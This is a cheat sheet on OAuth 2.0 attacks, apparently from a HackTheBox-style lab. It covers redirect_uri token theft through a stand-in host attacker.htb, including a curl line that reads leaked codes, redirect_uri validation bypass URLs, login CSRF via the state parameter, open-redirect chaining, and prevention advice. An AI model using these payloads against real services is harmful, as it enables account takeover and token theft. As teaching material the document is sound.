# OAuth Attacks

OAuth 2.0 is delegated authorization, common in SSO ("Login with X"). Entities:

- Resource owner: the user.
- Client: the app requesting access (academy.htb).
- Authorization server: authenticates the user and issues tokens (hubgit.htb).
- Resource server: holds the data (often the same as the auth server).

---

## Flows

Authorization request parameters: `client_id`, `redirect_uri`, `response_type` (`code` or `token`), `scope`, `state` (random CSRF nonce tying the request to the callback).

Authorization code grant (default, most secure):

```http
GET /auth?client_id=1337&redirect_uri=http://academy.htb/callback&response_type=code&scope=user&state=a45c12 HTTP/1.1
# user logs in -> redirect: GET /callback?code=<code>&state=a45c12
POST /token   client_id=1337&client_secret=SECRET&redirect_uri=...&grant_type=authorization_code&code=<code>
# -> {"access_token":"RsT5...","expires_in":3600}
GET /user_info   Authorization: Bearer RsT5...
```

Implicit grant: `response_type=token`, the access token comes straight back in the URL fragment (`/callback#access_token=...`). Simpler, less secure, removed in OAuth 2.1.

---

## Stealing Access Tokens (redirect_uri)

If the auth server does not verify `redirect_uri`, point it at your server and phish the victim with the link. Grab `client_id` by running the flow with your own account.

```http
http://hubgit.htb/authorization/auth?response_type=code&client_id=0e8f12335b0bf225&redirect_uri=http://attacker.htb/callback&state=somevalue
```

Victim logs in, their `code` lands in your logs. Complete the flow to trade it for the victim's access token:

```sh
curl http://attacker.htb/log            # read the leaked ?code=...
```
```http
GET /client/callback?code=<victim_code> HTTP/1.1
Host: hubgit.htb
Cookie: state=somevalue
# response Set-Cookie: access_token=...  -> replay it to impersonate the victim
```

### redirect_uri validation bypasses
Get the expected value by running the flow yourself, then try (when validation only checks prefix/substring):

```
http://academy.htb.attacker.htb/callback
http://academy.htb@attacker.htb/callback
http://attacker.htb/callback?a=http://academy.htb
http://attacker.htb/callback#http://academy.htb
```

Bypass components to abuse: subdomains, basic-auth creds (`@`), query params, URL fragments.

---

## Improper CSRF Protection (state)

If `state` is missing or predictable, mount a login-CSRF: log the victim into the attacker's account (so data they enter, e.g. payment info, lands in the attacker's account).

1. Get an authorization code for the attacker's own account.
2. Craft the callback URL with that code and send it to the victim.

```http
http://hubgit.htb/client/callback?code=<attacker_code>
```

The victim's browser completes the flow and is silently logged into the attacker's account. A valid, unpredictable `state` compared against a cookie value defeats this.

---

## Additional Vulnerabilities

- Reflected XSS: `client_id` / `redirect_uri` / `state` are often reflected as hidden fields in the authorization response. Unsanitised, that is reflected XSS on the auth server (account takeover).
- Open-redirect chaining: even with a correct origin allowlist on `redirect_uri`, an open redirect on the whitelisted client (`http://academy.htb/redirect?url=...`) forwards the code to the attacker. Passes validation, still leaks the code.
- Malicious client: register your own OAuth client, collect a victim's access token through it, then replay that token to another client that fails to check the token's intended audience.

---

## Prevention

Follow the standard strictly on every entity. Enforce an unpredictable `state`. Prefer the authorization code grant over implicit. Strictly validate `redirect_uri` against trusted origins. Store and transmit tokens over HTTPS only. Verify a token's intended client/audience. Add MFA.
